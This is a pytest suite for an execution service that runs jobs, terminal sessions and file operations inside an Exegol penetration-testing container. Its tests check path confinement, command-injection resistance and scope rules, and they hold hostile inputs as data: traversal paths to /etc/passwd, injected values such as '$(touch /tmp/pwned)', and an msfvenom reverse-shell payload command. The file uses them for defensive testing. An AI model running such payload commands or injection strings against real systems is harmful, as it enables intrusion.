"""Exec service against a throwaway container from the Exegol image (needs Docker + the image)."""
import time

import pytest

from magi.exec.service import ExecError, ExecService, Record


@pytest.fixture(scope="module")
def box(docker_client, exegol_image):
    c = docker_client.containers.run(exegol_image, entrypoint=["sleep", "infinity"], detach=True, name="magi-test-exec",
                                     labels={"source": "magi-test"}, auto_remove=True, init=True)
    c.exec_run(["mkdir", "-p", "/workspace"])
    yield c
    c.remove(force=True)


@pytest.fixture
def svc(box, docker_client):
    records: list[Record] = []
    s = ExecService(box.name, client=docker_client, soft_limit=3, poll=0.2, on_record=records.append)
    s.records = records  # type: ignore[attr-defined]
    return s


def test_short_command_completes(svc):
    r = svc.run("echo hello; echo oops >&2; exit 3")
    assert r.status == "done" and r.exit_code == 3 and r.stdout.strip() == "hello" and r.stderr.strip() == "oops"
    assert svc.records[-1].tool == "job_wait"


def test_long_command_becomes_job_and_survives(svc):
    t0 = time.time()
    r = svc.run("for i in 1 2 3 4 5 6; do echo tick $i; sleep 1; done; echo done")
    assert r.status == "running" and time.time() - t0 < 6
    assert "tick 1" in r.stdout
    r2 = svc.job_wait(r.job_id, 15)
    assert r2.status == "done" and r2.exit_code == 0 and "done" in r2.stdout.splitlines()[-1]
    assert any(j["job_id"] == r.job_id and j["status"] == "done" for j in svc.job_list())


def test_job_kill(svc, box):
    jid = svc.job_start("sleep 300; echo never")
    assert svc.job_status(jid)[0] == "running"
    assert svc.job_kill(jid)
    assert svc.job_status(jid)[0] == "done"
    _code, out = box.exec_run(["sh", "-c", "ps -eo args | grep -c '^sleep 300' || true"])
    assert out.decode().strip() == "0", "the job's process group must be gone"


def test_output_capture_is_bounded(svc):
    r = svc.run("head -c 300000 /dev/zero | tr '\\0' 'x'")
    assert r.status == "done" and r.truncated and len(r.stdout) < 70000 and "bytes omitted" in r.stdout


def test_jobs_see_the_exegol_toolset(svc):
    r = svc.run("for t in ffuf feroxbuster nuclei nmap; do command -v $t >/dev/null && printf '%s ' $t; done")
    assert r.status == "done" and "ffuf" in r.stdout and "feroxbuster" in r.stdout, r.stdout


def test_sessions_are_persistent_terminals(svc):
    name, new = svc.session_open("t1")
    assert new and svc.session_open("t1") == (name, False)
    svc.session_send("t1", "export MAGI_MARK=42")
    svc.session_send("t1", "echo mark=$MAGI_MARK")
    time.sleep(1.0)
    out = svc.session_read("t1", 20)
    assert "mark=42" in out
    assert svc.session_command("t1") in ("zsh", "bash")
    assert svc.read_file("transcripts/session-t1.log", limit=50)  # pipe-pane transcript exists
    svc.session_close("t1")
    with pytest.raises(ExecError):
        svc.session_command("t1")
    assert name == "magi-t1"


def test_file_ops_and_confinement(svc):
    p = svc.write_file("notes/a.txt", "line1\nline2\nline3\n")
    assert p == "/workspace/notes/a.txt"
    assert svc.read_file("notes/a.txt", offset=2, limit=1) == "line2\n"
    assert svc.read_file("notes/a.txt", offset=2, limit=1).total_lines == 3
    svc.edit_file("notes/a.txt", "line2", "LINE2")
    assert "LINE2" in svc.grep("LINE", "notes/")
    assert "a.txt" in svc.list_dir("notes")
    for bad in ("../etc/passwd", "/etc/passwd", "notes/../../root"):
        with pytest.raises(ExecError, match="outside"):
            svc.read_file(bad)
    svc.run("ln -sf /etc /workspace/notes/esc")
    with pytest.raises(ExecError, match="without following a link"):
        svc.read_file("notes/esc/passwd")
    with pytest.raises(ExecError, match="resolves outside"):
        svc.list_dir("notes/esc")
    with pytest.raises(ExecError):
        svc.edit_file("notes/a.txt", "nope", "x")


def test_pod_self_addresses_and_pod_side_resolution(svc, box):
    """The pod's own addresses are read inside it, never its gateway, and names resolve with its resolver, passed
    as arguments. A ScopeCheck bound to the pod allows its own address and that of an in-scope name."""
    from magi.engagement.models import ScopeEntry
    from magi.exec.scope import ScopeCheck

    box.reload()
    nets = box.attrs["NetworkSettings"]["Networks"].values()
    own = {n["IPAddress"] for n in nets if n.get("IPAddress")}
    gateways = {n["Gateway"] for n in nets if n.get("Gateway")}
    addrs = svc.self_addresses()
    assert own and own <= addrs, (own, addrs)
    assert not gateways & addrs and not {"127.0.0.1", "0.0.0.0", "::1"} & addrs

    box.exec_run(["sh", "-c", "echo '203.0.113.77 pod-only.magi.test' >> /etc/hosts"])
    got = svc.resolve_many(["pod-only.magi.test", "nx.invalid", "x;touch /tmp/pwned", "$(touch /tmp/pwned)"])
    assert got == {"pod-only.magi.test": ({"203.0.113.77"}, ""), "nx.invalid": (set(), ""),
                   "x;touch /tmp/pwned": (set(), ""), "$(touch /tmp/pwned)": (set(), "")}
    assert box.exec_run(["test", "-e", "/tmp/pwned"]).exit_code != 0

    sc = ScopeCheck.from_entries([ScopeEntry(kind="host", value="pod-only.magi.test")])
    sc.bind_pod(svc)
    me = min(own)
    assert sc.verdict(f"msfvenom -p linux/x64/shell_reverse_tcp LHOST={me} LPORT=4444 -f elf -o s.elf") is None
    assert sc.verdict("nmap -p 80 203.0.113.77") is None
    for gw in gateways:
        assert sc.verdict(f"nmap {gw}") is not None
